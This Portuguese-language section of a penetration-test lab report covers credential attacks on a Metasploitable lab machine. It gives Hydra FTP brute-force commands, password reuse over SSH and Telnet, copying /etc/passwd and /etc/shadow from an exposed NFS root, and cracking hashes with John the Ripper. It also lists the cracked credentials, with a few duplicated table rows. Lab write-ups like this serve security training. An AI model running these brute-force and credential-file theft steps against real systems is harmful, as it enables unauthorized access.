[← Voltar ao Relatório Principal](../README.md)

---

# 03 — Credenciais e Acesso Lateral

> *"Uma senha reutilizada é a chave de todas as portas."*

<p>
  <img src="https://img.shields.io/badge/SEVERIDADE-ALTA-orange?style=for-the-badge" alt="Alto"/>
  <img src="https://img.shields.io/badge/CONTAS-7_comprometidas-red?style=for-the-badge" alt="7 contas"/>
  <img src="https://img.shields.io/badge/MÉTODO-Brute_Force_+_Reuse-yellow?style=for-the-badge" alt="Método"/>
</p>

---

## Mapa de Credenciais Comprometidas

| # | Usuário | Senha | Origem | Serviços Validados |
|:-:|:--------|:------|:-------|:-------------------|
| 1 | `msfadmin` | `msfadmin` | Hydra FTP | FTP ✅ SSH ✅ Telnet ✅ |
| 2 | `postgres` | `postgres` | Hydra FTP | FTP ✅ SSH ✅ PostgreSQL ✅ |
| 1 | `msfadmin` | `msfadmin` | Hydra FTP | FTP SSH Telnet |
| 2 | `postgres` | `postgres` | Hydra FTP | FTP SSH PostgreSQL |
| 3 | `service` | `service` | Hydra FTP / John | FTP SSH |
| 4 | `sys` | `batman` | John Shadow | SSH |
| 5 | `klog` | `123456789` | John Shadow | Sistema |
| 6 | `tomcat` | `tomcat` | Padrão | Tomcat Manager |
| 7 | `admin` | `password` | Padrão | DVWA |

> As 3 primeiras credenciais foram utilizadas em **múltiplos serviços** — demonstrando credential reuse generalizado.

---

## Fase 1 — Brute Force FTP (Hydra)

### Comando

```bash
hydra -L wordlists/users.txt -P wordlists/passwords.txt ftp://192.168.100.227
```

### Resultado

```
[21][ftp] host: 192.168.100.227   login: msfadmin    password: msfadmin
[21][ftp] host: 192.168.100.227   login: postgres    password: postgres
[21][ftp] host: 192.168.100.227   login: service     password: service
```

> 📄 Evidência: [`logs/ftp_bruteforce.txt`](../logs/ftp_bruteforce.txt)

---

## Fase 2 — Credential Reuse via SSH

As credenciais do FTP foram testadas contra SSH com sucesso em todos os casos:

### msfadmin → SSH ✅

```bash
sshpass -p msfadmin ssh -oHostKeyAlgorithms=+ssh-rsa \
  msfadmin@192.168.100.227 "id && hostname && uname -a"
```

```
uid=1000(msfadmin) gid=1000(msfadmin) groups=4(adm),24(cdrom)...
metasploitable
Linux metasploitable 2.6.24-16-server ... i686 GNU/Linux
```

> 📄 [`logs/ssh_msfadmin.txt`](../logs/ssh_msfadmin.txt)

---

### sys → SSH ✅ (senha crackada do shadow)

```bash
sshpass -p batman ssh -oStrictHostKeyChecking=no \
  sys@192.168.100.227 "id && hostname && uname -a"
```

```
uid=3(sys) gid=3(sys) groups=3(sys),4(adm)
metasploitable
```

> 📄 [`logs/ssh_sys.txt`](../logs/ssh_sys.txt)

---

### service → SSH ✅

```bash
sshpass -p service ssh -oStrictHostKeyChecking=no \
  service@192.168.100.227 "id && hostname && uname -a"
```

```
uid=1002(service) gid=1002(service) groups=1002(service)
```

> 📄 [`logs/ssh_service.txt`](../logs/ssh_service.txt)

---

### postgres → SSH ✅

```bash
sshpass -p postgres ssh -oStrictHostKeyChecking=no \
  postgres@192.168.100.227 "id && hostname && uname -a"
```

```
uid=108(postgres) gid=117(postgres) groups=117(postgres),113(ssl-cert)
```

> 📄 [`logs/ssh_postgres.txt`](../logs/ssh_postgres.txt)

---

## Fase 3 — Telnet Reuse (msfadmin)

Automação via Expect para login determinístico:

```bash
# scripts/telnet_msfadmin.exp
spawn telnet 192.168.100.227
expect "login:" { send "msfadmin\r" }
expect "Password:" { send "msfadmin\r" }
expect "$" { send "id && hostname && uname -a\r" }
```

### Prova Visual

![Telnet msfadmin](../assets/telnet-msfadmin.png)

> 📄 Evidência: [`logs/telnet_msfadmin.log`](../logs/telnet_msfadmin.log) · [`scripts/telnet_msfadmin.exp`](../scripts/telnet_msfadmin.exp)

---

## Fase 4 — Cracking do /etc/shadow

### Obtenção via NFS

```bash
# Filesystem inteiro montado (ver seção Dados Expostos)
sudo mount -t nfs 192.168.100.227:/ mounts/root
sudo cp mounts/root/etc/passwd loot/metasploitable-passwd
sudo cp mounts/root/etc/shadow loot/metasploitable-shadow
```

### Unshadow + John the Ripper

```bash
# Merge para formato crackável
unshadow loot/metasploitable-passwd loot/metasploitable-shadow > loot/unshadowed.txt

# Crack com rockyou
john --wordlist=/usr/share/wordlists/rockyou.txt loot/unshadowed.txt
```

### Resultado do Cracking

```
sys      : batman       (uid=3)
klog     : 123456789    (uid=103)
service  : service      (uid=1002)

Status: 3/7 hashes cracked
```

> 📄 Evidência: [`logs/john_shadow.txt`](../logs/john_shadow.txt) · [`loot/unshadowed.txt`](../loot/unshadowed.txt)

---

## Fluxo de Movimentação Lateral

```mermaid
%%{init: {'theme': 'dark', 'themeVariables': {'primaryColor': '#0d1117', 'lineColor': '#00ff41', 'primaryTextColor': '#c9d1d9'}}}%%
graph TD
    HYD["🔨 Hydra<br/>FTP Brute Force"] -->|msfadmin| FTP["📁 FTP :21"]
    HYD -->|postgres| FTP
    HYD -->|service| FTP
    
    FTP -->|"credential reuse"| SSH["🔐 SSH :22"]
    FTP -->|"credential reuse"| TEL["📟 Telnet :23"]
    FTP -->|"credential reuse"| PG["🐘 PostgreSQL :5432"]
    
    NFS["📂 NFS :2049<br/>/ exportado"] -->|"/etc/shadow"| JOHN["💀 John the Ripper"]
    JOHN -->|"sys:batman"| SSH
    JOHN -->|"klog:123456789"| SYSTEM["⚙️ Sistema"]
    JOHN -->|"service:service"| SSH
    
    DEFAULT["📋 Credenciais Padrão"] -->|"tomcat:tomcat"| TOMCAT["☕ Tomcat :8180"]
    DEFAULT -->|"admin:password"| DVWA["🌐 DVWA :80"]
    DEFAULT -->|"root:sem senha"| MYSQL["🐬 MySQL :3306"]
    
    style HYD fill:#0d1117,stroke:#f0883e,color:#f0883e,stroke-width:2px
    style JOHN fill:#0d1117,stroke:#ff0033,color:#ff0033,stroke-width:2px
    style DEFAULT fill:#0d1117,stroke:#a371f7,color:#a371f7,stroke-width:2px
    style FTP fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style SSH fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style TEL fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style PG fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style NFS fill:#161b22,stroke:#00ff41,color:#c9d1d9
    style SYSTEM fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style TOMCAT fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style DVWA fill:#161b22,stroke:#58a6ff,color:#c9d1d9
    style MYSQL fill:#161b22,stroke:#58a6ff,color:#c9d1d9
```

![Fluxo de Movimentação Lateral](../assets/diagrams/03-credenciais.png)


---

## Wordlists Utilizadas

| Arquivo | Conteúdo | Uso |
|:--------|:---------|:----|
| [`wordlists/users.txt`](../wordlists/users.txt) | Lista customizada de usernames | Hydra FTP |
| [`wordlists/passwords.txt`](../wordlists/passwords.txt) | Lista customizada de senhas | Hydra FTP |
| `/usr/share/wordlists/rockyou.txt` | Wordlist padrão Kali | John the Ripper |

---

[⬅️ Anterior: Backdoors](02-backdoors.md) · [➡️ Próximo: Aplicações Web](04-aplicacoes-web.md)
